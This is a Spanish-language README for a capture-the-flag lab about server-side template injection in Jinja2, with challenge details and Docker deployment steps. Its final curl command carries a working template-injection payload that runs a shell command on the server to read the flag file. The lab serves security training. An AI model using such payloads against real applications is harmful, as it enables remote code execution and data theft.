# Web: Server-Side Template Injection (SSTI) — CyberReport Studio

Reto web para la plataforma de ciberseguridad OPS:RANGE / CiberSistema CTF.

## Resumen del Reto
- **Nombre:** Web: Server-Side Template Injection (SSTI)
- **Slug:** `ssti-template-vault`
- **Categoría:** Web
- **Dificultad:** Media
- **Puntos:** 250
- **Puerto expuesto:** 80
- **Límites de recursos:** CPU 0.5, Memoria 256MB, Tiempo máximo 60 min
- **Vulnerabilidad principal:** CWE-1336 (Server-Side Template Injection en Jinja2)

## Estructura de Archivos
- `Dockerfile`: Definición de la imagen del contenedor con etiquetas estandarizadas `ctf.*`.
- `app.py`: Servidor HTTP interactivo con interfaz web CyberReport Studio.
- `HINTS.json`: Pistas pedagógicas progresivas para los estudiantes.
- `SOLUTION.md`: Guía de solución completa y remediaciones recomendadas.
- `README.md`: Este documento de especificación.

## Despliegue Local con Docker

Para construir y levantar el contenedor individualmente de forma manual:

```bash
docker build -t ctf-lab-ssti-template-vault:v1.0 .
docker run -d --name ctf_ssti_lab -p 8080:80 ctf-lab-ssti-template-vault:v1.0
```

Acceso al servicio web:
```bash
http://localhost:8080
```

Verificación del endpoint de salud:
```bash
curl http://localhost:8080/health
```

Verificación de la vulnerabilidad:
```bash
curl -s -X POST http://localhost:8080/preview \
  -d "analyst=tester" \
  -d "title=audit" \
  -d "template={{ cycler.__init__.__globals__.os.popen('cat /flag.txt').read() }}"
```
